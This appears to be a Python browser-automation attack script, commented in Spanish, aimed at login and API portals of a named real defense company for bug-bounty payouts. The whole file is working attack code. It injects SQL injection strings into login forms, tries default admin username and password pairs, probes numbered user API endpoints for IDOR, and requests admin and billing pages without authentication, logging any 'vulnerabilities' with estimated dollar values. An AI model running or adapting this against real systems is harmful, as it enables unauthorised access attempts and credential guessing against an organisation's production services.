"""
🎯 ANDURIL INDUSTRIES - ATAQUE COMPLETO
Aplicando TODOS los playbooks: SQL/NoSQL, IDOR, Business Logic, Auth Bypass
Target: $50 - $25,000 bounties
"""
import sys, io, time, json, os, subprocess
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except:
    print("DrissionPage missing"); sys.exit(1)

log_file = 'anduril_attack.log'
vulns_file = 'anduril_vulns.json'
screenshot_dir = 'anduril_attack_screens'
vulnerabilities = []
screenshot_count = 0
tests_run = 0

os.makedirs(screenshot_dir, exist_ok=True)
open(log_file, 'w').close()

def log(msg):
    line = f"[{datetime.now().strftime('%H:%M:%S')}] {msg}"
    print(line)
    with open(log_file, 'a', encoding='utf-8') as f:
        f.write(line + '\n')

def screenshot(page, desc):
    global screenshot_count
    screenshot_count += 1
    filename = f"{screenshot_count:03d}_{desc}.png"
    filepath = os.path.join(screenshot_dir, filename)
    try:
        page.get_screenshot(path=filepath)
        log(f"  📸 {filename}")
    except: pass

def vuln(vtype, severity, detail, url='', payload=''):
    global vulnerabilities
    vulnerabilities.append({
        'id': len(vulnerabilities) + 1,
        'type': vtype,
        'severity': severity,
        'detail': detail,
        'url': url,
        'payload': payload,
        'timestamp': datetime.now().isoformat()
    })
    log(f"  🚨 [{severity}] {vtype}")
    log(f"     {detail}")
    
    with open(vulns_file, 'w') as f:
        json.dump(vulnerabilities, f, indent=2)

def test(name):
    global tests_run
    tests_run += 1
    log(f"\n{'='*70}")
    log(f"TEST #{tests_run}: {name}")
    log(f"{'='*70}")

def connect():
    if 'brave.exe' not in subprocess.run(['tasklist'], capture_output=True, text=True).stdout:
        return None
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    return ChromiumPage(addr_or_opts=co)

log("="*70)
log("🎯 ANDURIL INDUSTRIES - ATAQUE COMPLETO")
log("="*70)
log("Bounties: $50 - $25,000")
log("Playbooks: SQL/NoSQL, IDOR, Business Logic, Auth Bypass")
log("="*70)

page = connect()
if not page:
    log("ERROR: Brave not found"); sys.exit(1)

log("✅ Conectado\n")

# Portales conocidos
portals = [
    'https://portal.anduril.com',
    'https://app.anduril.com',
    'https://login.anduril.com',
    'https://auth.anduril.com'
]

# CATEGORÍA 1: SQL/NoSQL INJECTION
test("SQL/NoSQL Injection en Login Forms")

sql_payloads = [
    "' OR '1'='1'--",
    "admin'--",
    "' OR 1=1--",
    "admin' OR '1'='1",
]

for portal in portals[:2]:  # Primeros 2
    log(f"\n  Portal: {portal}")
    
    try:
        page.get(portal, timeout=10)
        time.sleep(2)
        
        # Buscar form de login
        has_form = page.run_js('''
            (function() {
                var email = document.querySelector('input[type="email"], input[name*="email"], input[name*="user"]');
                var pass = document.querySelector('input[type="password"]');
                return email && pass;
            })()
        ''')
        
        if has_form:
            log(f"    ✅ Login form detectado")
            screenshot(page, f"login_{portal.split('//')[1].split('.')[0]}")
            
            for payload in sql_payloads[:2]:
                log(f"\n    Payload: {payload}")
                
                # Inyectar
                page.run_js(f'''
                    var email = document.querySelector('input[type="email"], input[name*="email"]');
                    var pass = document.querySelector('input[type="password"]');
                    if (email && pass) {{
                        email.value = "{payload}";
                        pass.value = "test";
                    }}
                ''')
                
                # Submit
                page.run_js('''
                    var btn = document.querySelector('button[type="submit"], input[type="submit"]');
                    if (btn) btn.click();
                ''')
                
                time.sleep(2)
                
                # Check resultado
                url_now = page.url
                html = page.html.lower()
                
                if 'error' in html or 'sql' in html or 'syntax' in html:
                    log(f"      ⚠️  SQL error visible")
                    vuln('SQL_INJECTION', 'HIGH', f'SQL error exposed en {portal}', url_now, payload)
                    screenshot(page, f"sqli_error_{len(vulnerabilities)}")
                
                elif 'login' not in url_now and url_now != portal:
                    log(f"      ⚠️  Redirect detectado: {url_now}")
                    vuln('SQL_BYPASS', 'CRITICAL', f'Possible SQL injection bypass', url_now, payload)
                    screenshot(page, f"sql_bypass_{len(vulnerabilities)}")
                
                time.sleep(0.5)
        else:
            log(f"    ℹ️  No login form")
    
    except Exception as e:
        log(f"    Error: {str(e)[:50]}")

# CATEGORÍA 2: DEFAULT CREDENTIALS
test("Default Credentials Testing")

default_creds = [
    ('admin', 'admin'),
    ('admin', 'password'),
    ('admin', 'Admin123'),
]

for portal in portals[:2]:
    log(f"\n  Portal: {portal}")
    
    try:
        page.get(portal, timeout=10)
        time.sleep(2)
        
        for usr, pwd in default_creds:
            log(f"    Trying: {usr}/{pwd}")
            
            page.run_js(f'''
                var email = document.querySelector('input[type="email"], input[type="text"]');
                var pass = document.querySelector('input[type="password"]');
                if (email && pass) {{
                    email.value = "{usr}";
                    pass.value = "{pwd}";
                    var btn = document.querySelector('button[type="submit"]');
                    if (btn) btn.click();
                }}
            ''')
            
            time.sleep(2)
            
            url_now = page.url
            if 'login' not in url_now:
                log(f"      🚨 CREDENTIALS WORK!")
                vuln('DEFAULT_CREDS', 'CRITICAL', f'Default credentials: {usr}/{pwd}', url_now, f'{usr}:{pwd}')
                screenshot(page, f"default_creds_{len(vulnerabilities)}")
            
            time.sleep(0.5)
    
    except Exception as e:
        log(f"    Error: {str(e)[:50]}")

# CATEGORÍA 3: IDOR Testing
test("IDOR en API Endpoints")

# Buscar endpoints API
api_endpoints = [
    '/api/users/1',
    '/api/v1/users/1',
    '/api/profile/1',
    '/api/systems/1',
]

for portal in portals[:1]:
    base = portal.rstrip('/')
    
    for endpoint in api_endpoints:
        test_url = base + endpoint
        log(f"\n  Testing: {test_url}")
        
        try:
            result = page.run_js(f'''
                (async () => {{
                    try {{
                        const resp = await fetch('{test_url}');
                        return {{status: resp.status, hasData: resp.status === 200}};
                    }} catch(e) {{
                        return {{error: true}};
                    }}
                }})()
            ''')
            
            if result and result.get('hasData'):
                log(f"    ⚠️  Endpoint accesible!")
                vuln('IDOR', 'HIGH', f'API endpoint accesible sin auth: {endpoint}', test_url, '')
        
        except Exception as e:
            pass
        
        time.sleep(0.3)

# CATEGORÍA 4: Business Logic - Feature Access
test("Business Logic - Unauthorized Feature Access")

# Intentar acceder features premium sin auth
premium_endpoints = [
    '/admin',
    '/dashboard',
    '/api/admin/users',
    '/settings/billing',
]

for portal in portals[:1]:
    base = portal.rstrip('/')
    
    for endpoint in premium_endpoints:
        test_url = base + endpoint
        log(f"\n  Testing: {test_url}")
        
        try:
            page.get(test_url, timeout=10)
            time.sleep(2)
            
            url_now = page.url
            title = page.run_js('document.title') or ''
            
            if '404' not in title and '403' not in title and 'login' not in url_now.lower():
                log(f"    ⚠️  Feature accesible!")
                log(f"    Title: {title}")
                vuln('BUSINESS_LOGIC', 'HIGH', f'Premium feature accesible: {endpoint}', url_now, '')
                screenshot(page, f"feature_access_{len(vulnerabilities)}")
        
        except Exception as e:
            pass
        
        time.sleep(0.5)

# REPORTE FINAL
log("\n" + "="*70)
log("📊 ATAQUE COMPLETADO - REPORTE")
log("="*70)
log(f"\nTests ejecutados: {tests_run}")
log(f"Screenshots: {screenshot_count}")
log(f"Vulnerabilidades: {len(vulnerabilities)}")

if vulnerabilities:
    log("\n🚨 VULNERABILIDADES ENCONTRADAS:")
    
    by_severity = {'CRITICAL': [], 'HIGH': [], 'MEDIUM': [], 'LOW': []}
    for v in vulnerabilities:
        by_severity[v['severity']].append(v)
    
    total_value = 0
    for sev in ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW']:
        if by_severity[sev]:
            log(f"\n  [{sev}]:")
            for v in by_severity[sev]:
                log(f"    #{v['id']}: {v['type']}")
                log(f"         {v['detail']}")
            
            # Valor estimado
            vals = {'CRITICAL': 15000, 'HIGH': 6000, 'MEDIUM': 1500, 'LOW': 200}
            total_value += len(by_severity[sev]) * vals[sev]
    
    log(f"\n💰 VALOR ESTIMADO: ${total_value:,}")
    log(f"\n✅ SIGUIENTE: Preparar reportes para HackerOne")
    log(f"📄 Vulnerabilidades guardadas: {vulns_file}")

else:
    log("\n✅ No se encontraron vulnerabilidades")
    log("   Anduril tiene seguridad robusta")
    log("   Considerar:")
    log("   - Testing manual profundo")
    log("   - Análisis de código fuente si disponible")
    log("   - Otros vectores de ataque")

log(f"\n📸 Screenshots: {screenshot_dir}/")
log(f"💾 Log completo: {log_file}")
log("="*70)
